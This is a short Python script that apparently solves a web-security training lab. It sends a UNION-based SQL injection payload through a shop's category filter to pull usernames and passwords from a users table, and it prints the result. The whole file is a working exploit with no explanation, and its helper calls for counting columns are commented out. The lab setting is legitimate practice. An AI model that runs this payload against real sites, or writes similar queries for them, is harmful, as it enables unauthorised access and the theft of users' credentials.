import requests
from sqli import get_columns_union, check_string_columns, get_columns_order_by

session = requests.session()
url = 'https://0a7c00cf0358997581199df300170067.web-security-academy.net/'

# columns = get_columns_union(url, 'filter?category=')
# get_columns_order_by(url, 'filter?category=')
# check_string_columns(url, 'filter?category=', columns)

payload = "' UNION SELECT null, username||'~'||password from users -- "

response = session.get(url + 'filter?category=' + payload)
print(response.text)